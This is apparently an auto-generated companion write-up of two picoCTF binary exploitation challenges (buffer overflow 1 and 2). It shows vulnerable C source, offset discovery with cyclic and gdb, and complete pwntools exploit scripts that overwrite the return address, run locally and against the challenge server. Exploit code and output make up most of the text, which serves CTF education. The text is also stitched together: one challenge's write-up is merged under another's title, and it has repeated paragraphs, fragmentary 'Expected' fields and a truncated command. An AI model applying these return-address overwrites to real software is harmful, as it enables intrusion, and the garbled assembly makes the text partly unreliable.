# buffer overflow 1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AD577AD4C0CB177B`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2022/Binary_Exploitation/buffer_overflow_1.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2022/Binary_Exploitation/buffer_overflow_1.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/258

## Concept

Challenge link: https://learn.cylabacademy.org/library/258

## Objective

Reproduce the documented solution for buffer overflow 1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Analyze the given files
- Analyze the given files (command 2)
- Manually identifying the offset

## Tools

netcat, python, pwntools, gdb, objdump, file

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/258

**Expected:** Level: Medium
Points: 200
Tags: picoCTF 2022, Binary Exploitation
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: SANJAY C / PALASH OSWAL

Description:
Control the return address

Now we're cooking! You can overflow the buffer and return to the flag function in the program.
You can view source here. And connect with it using nc saturn.picoctf.net 64722

Hints:
1. Make sure you consider big Endian vs small Endian.
2. Changing the address of the return pointer can call different functions.

### analysis: Analyze the given files

Let's start by looking at the given files. First the C source code We have a main function that calls a vuln function that is vulnerable to a buffer overflow due to the unbounded gets call. If we input more than BUFSIZE, that is 32 characters/bytes, we can overwrite the return address on the stack to call the win function instead of returning to main. The vuln file is a 32-bit ELF binary

```c
#include 
#include 
#include 
#include 
#include 
#include "asm.h"

#define BUFSIZE 32
#define FLAGSIZE 64

void win() {
  char buf[FLAGSIZE];
  FILE *f = fopen("flag.txt","r");
  if (f == NULL) {
    printf("%s %s", "Please create 'flag.txt' in this directory with your",
                    "own debugging flag.\n");
    exit(0);
  }

  fgets(buf,FLAGSIZE,f);
  printf(buf);
}

void vuln(){
  char buf[BUFSIZE];
  gets(buf);

  printf("Okay, time to return... Fingers Crossed... Jumping to 0x%x\n", get_return_address());
}

int main(int argc, char **argv){

  setvbuf(stdout, NULL, _IONBF, 0);
  
  gid_t gid = getegid();
  setresgid(gid, gid, gid);

  puts("Please enter your string: ");
  vuln();
  return 0;
}
```

**Expected:** return address on the stack to call the win function instead of returning to main.

### analysis: Analyze the given files (command 2)

Let's start by looking at the given files. First the C source code We have a main function that calls a vuln function that is vulnerable to a buffer overflow due to the unbounded gets call. If we input more than BUFSIZE, that is 32 characters/bytes, we can overwrite the return address on the stack to call the win function instead of returning to main. The vuln file is a 32-bit ELF binary

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_1]
└─$ file vuln
vuln: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=685b06b911b19065f27c2d369c18ed09fbadb543, for GNU/Linux 3.2.0, not stripped
```

**Expected:** return address on the stack to call the win function instead of returning to main.

### analysis: Manually identifying the offset

Next, we need to identify the offset on the stack to the return address from vuln. If we send a specific sequence of characters that is a de Bruijn sequence we can easily calculate the offset to the memory address. Creation of such a sequence can be done with pwntools cyclic or metasploit's msf-pattern_create. And the lookup of the offset can then be done with cyclic or msf-pattern_offset. We create a string that is a bit longer than 32 bytes, say 100 bytes. Then we try it out locally The return

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_1]
└─$ ~/python_venvs/pwntools/bin/cyclic 100
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_1]
└─$ ~/python_venvs/pwntools/bin/cyclic 100 > pattern_100.txt
```

**Expected:** return address from vuln.

### analysis: Manually identifying the offset (command 2)

Next, we need to identify the offset on the stack to the return address from vuln. If we send a specific sequence of characters that is a de Bruijn sequence we can easily calculate the offset to the memory address. Creation of such a sequence can be done with pwntools cyclic or metasploit's msf-pattern_create. And the lookup of the offset can then be done with cyclic or msf-pattern_offset. We create a string that is a bit longer than 32 bytes, say 100 bytes. Then we try it out locally The return

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_1]
└─$ cat pattern_100.txt | ./vuln
Please enter your string:
Okay, time to return... Fingers Crossed... Jumping to 0x6161616c
zsh: done                cat pattern_100.txt |
zsh: segmentation fault  ./vuln
```

**Expected:** return address from vuln.

### analysis: Manually identifying the offset (command 3)

Next, we need to identify the offset on the stack to the return address from vuln. If we send a specific sequence of characters that is a de Bruijn sequence we can easily calculate the offset to the memory address. Creation of such a sequence can be done with pwntools cyclic or metasploit's msf-pattern_create. And the lookup of the offset can then be done with cyclic or msf-pattern_offset. We create a string that is a bit longer than 32 bytes, say 100 bytes. Then we try it out locally The return

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_1]
└─$ ~/python_venvs/pwntools/bin/cyclic -l 0x6161616c
44
```

**Expected:** return address from vuln.

### analysis: Get the addess of the win function

Now we need to find out the virtual address of the win function. This can be done with objdump Or with gdb So the address to win is 0x080491f6.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_1]
└─$ objdump -t vuln | grep win
080491f6 g     F .text  0000008b              win
```

### analysis: Get the addess of the win function (command 2)

Now we need to find out the virtual address of the win function. This can be done with objdump Or with gdb So the address to win is 0x080491f6.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_1]
└─$ gdb -batch -ex 'info functions' vuln | grep win
0x080491f6  win
```

### exploitation: Write an exploit

Let's write a small exploit in Python with the help of pwntools Note that I used sys.stdout.buffer.write here rather than print. print will most likely UTF-8 encode your output and it won't work! And then we try it out locally It works, but later the program crashes due to un invalid memory address after the win function. We can ignore this.

```python
#!/usr/bin/python

from pwn import *
import sys

# Use either cyclic or msf-pattern_create/msf-pattern_offset to find the correct offset
offset = 44
padding = b'A'

win = p32(0x080491f6)      # Address to win function
payload = padding*offset + win
    
sys.stdout.buffer.write(payload)
```

**Expected:** output and it won't work! And then we try it out locally It works, but later the program crashes due to un invalid memory address after the win function.

### exploitation: Write an exploit (command 2)

Let's write a small exploit in Python with the help of pwntools Note that I used sys.stdout.buffer.write here rather than print. print will most likely UTF-8 encode your output and it won't work! And then we try it out locally It works, but later the program crashes due to un invalid memory address after the win function. We can ignore this.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_1]
└─$ echo "<REDACTED_FLAG>" > flag.txt

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_1]
└─$ ~/python_venvs/pwntools/bin/python local_exploit.py | ./vuln
Please enter your string:
Okay, time to return... Fingers Crossed... Jumping to 0x80491f6
<REDACTED_FLAG>
zsh: done                ~/python_venvs/pwntools/bin/python local_exploit.py |
zsh: segmentation fault  ./vuln
```

**Expected:** output and it won't work! And then we try it out locally It works, but later the program crashes due to un invalid memory address after the win function.

### flag_recovery: Get the flag

Finally, we modify the Python script to connect to the server instead And then we run the script to get the flag For additional information, please see the references below.

```python
#!/usr/bin/python

from pwn import *

SERVER = 'saturn.picoctf.net'
PORT = 64722

io = remote(SERVER, PORT)

# Use either cyclic or msf-pattern_create/msf-pattern_offset to find the correct offset
offset = 44
padding = b'A'

win = p32(0x080491f6)      # Address to win function
payload = padding*offset + win
    
sys.stdout.buffer.write(payload)
    
io.sendline(payload)
print(io.recvallS())
io.close()
```

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_1]
└─$ ~/python_venvs/pwntools/bin/python remote_exploit.py             
[+] Opening connection to saturn.picoctf.net on port 64722: Done
[+] Receiving all data: Done (127B)
[*] Closed connection to saturn.picoctf.net port 64722
Please enter your string: 
Okay, time to return... Fingers Crossed... Jumping to 0x80491f6
<REDACTED_FLAG>

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/259

**Expected:** Level: Medium
Points: 300
Tags: picoCTF 2022, Binary Exploitation, gets, arguments_on_the_stack
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: SANJAY C / PALASH OSWAL

Description:
Control the return address and arguments

This time you'll need to control the arguments to the function you return to! 
Can you get the flag from this program?

You can view source here. And connect with it using nc saturn.picoctf.net 52580

Hints:
1. Try using GDB to print out the stack once you write to it.

### analysis: Analyze the given files

Let's start by looking at the given files. First the C source code. Compared to the previous challenge the major differences are: The argument checks in the win function No printing of the memory address to help us The slightly larger BUFSIZE of 100 bytes. The vuln file is still a 32-bit non-stripped ELF binary

```c
#include 
#include 
#include 
#include 
#include 

#define BUFSIZE 100
#define FLAGSIZE 64

void win(unsigned int arg1, unsigned int arg2) {
  char buf[FLAGSIZE];
  FILE *f = fopen("flag.txt","r");
  if (f == NULL) {
    printf("%s %s", "Please create 'flag.txt' in this directory with your",
                    "own debugging flag.\n");
    exit(0);
  }

  fgets(buf,FLAGSIZE,f);
  if (arg1 != 0xCAFEF00D)
    return;
  if (arg2 != 0xF00DF00D)
    return;
  printf(buf);
}

void vuln(){
  char buf[BUFSIZE];
  gets(buf);
  puts(buf);
}

int main(int argc, char **argv){

  setvbuf(stdout, NULL, _IONBF, 0);
  
  gid_t gid = getegid();
  setresgid(gid, gid, gid);

  puts("Please enter your string: ");
  vuln();
  return 0;
}
```

### analysis: Analyze the given files (command 2)

Let's start by looking at the given files. First the C source code. Compared to the previous challenge the major differences are: The argument checks in the win function No printing of the memory address to help us The slightly larger BUFSIZE of 100 bytes. The vuln file is still a 32-bit non-stripped ELF binary

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_2]
└─$ file vuln
vuln: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=a429aa852db1511dec3f0143d93e5b1e80e4d845, for GNU/Linux 3.2.0, not stripped
```

### analysis: Manually identifying the offset

Let's create a de Bruijn sequence that is 200 bytes long. Then we try it out locally to find the offset with gdb So the offset on the stack to the return address is 112 bytes.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_2]
└─$ ~/python_venvs/pwntools/bin/cyclic 200 > pattern_200.txt
```

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_2]
└─$ gdb -q vuln                 
Reading symbols from vuln...
(No debugging symbols found in vuln)
(gdb) run < pattern_200.txt 
Starting program: /mnt/hgfs/CTFs/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_2/vuln < pattern_200.txt
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".
Please enter your string: 
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab

Program received signal SIGSEGV, Segmentation fault.
0x62616164 in ?? ()
(gdb) exit
A debugging session is active.

        Inferior 1 [process 87839] will be killed.

Quit anyway? (y or n) y

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_2]
└─$ ~/python_venvs/pwntools/bin/cyclic -l 0x6261

### analysis: Get the addess of the win function

Now we need to find out the virtual address of the win function. This can be done with objdump or gdb So the address to win is 0x08049296.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_2]
└─$ objdump -t vuln | grep win
08049296 g     F .text  000000a2              win

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_2]
└─$ gdb -batch -ex 'info functions' vuln | grep win
0x08049296  win
```

### exploitation: Write an exploit

Let's write a small exploit in Python with the help of pwntools And then we try it out locally It works, but later the program crashes due to un invalid memory address after the win function. We can ignore this.

```python
#!/usr/bin/python

from pwn import *
import sys

offset = 112
padding = b'A'

win = p32(0x08049296)       # Address to win function
dummy = p32(0x42424242)     # Fake return address
arg_1 = p32(0xCAFEF00D)     # Argument 1
arg_2 = p32(0xF00DF00D)     # Argument 2

payload = padding*offset + win + dummy + arg_1 + arg_2
    
sys.stdout.buffer.write(payload)
```

### exploitation: Write an exploit (command 2)

Let's write a small exploit in Python with the help of pwntools And then we try it out locally It works, but later the program crashes due to un invalid memory address after the win function. We can ignore this.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_2]
└─$ echo "<REDACTED_FLAG>" > flag.txt

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_2]
└─$ ~/python_venvs/pwntools/bin/python local_exploit.py | ./vuln
Please enter your string:
���AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA�4321
<REDACTED_FLAG>
zsh: done                ~/python_venvs/pwntools/bin/python local_exploit.py |
zsh: segmentation fault  ./vuln
```

### flag_recovery: Get the flag

Let's modify the Python script to connect to the server instead And then we run the script to get the flag For additional information, please see the references below.

```python
#!/usr/bin/python

from pwn import *

SERVER = 'saturn.picoctf.net'
PORT = 52580

io = remote(SERVER, PORT)

offset = 112
padding = b'A'

win = p32(0x08049296)       # Address to win function
dummy = p32(0x42424242)     # Fake return address
arg_1 = p32(0xCAFEF00D)     # Argument 1
arg_2 = p32(0xF00DF00D)     # Argument 2

payload = padding*offset + win + dummy + arg_1 + arg_2
    
io.sendline(payload)
print(io.recvallS())
io.close()
```

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_2]
└─$ ~/python_venvs/pwntools/bin/python remote_exploit.py
[+] Opening connection to saturn.picoctf.net on port 52580: Done
[+] Receiving all data: Done (190B)
[*] Closed connection to saturn.picoctf.net port 52580
Please enter your string: 
ð
<REDACTED_FLAG>

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2022/Binary_Exploitation/buffer_overflow_1.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2022/Binary_Exploitation/buffer_overflow_1.md
- Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2022/Binary_Exploitation/buffer_overflow_2.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
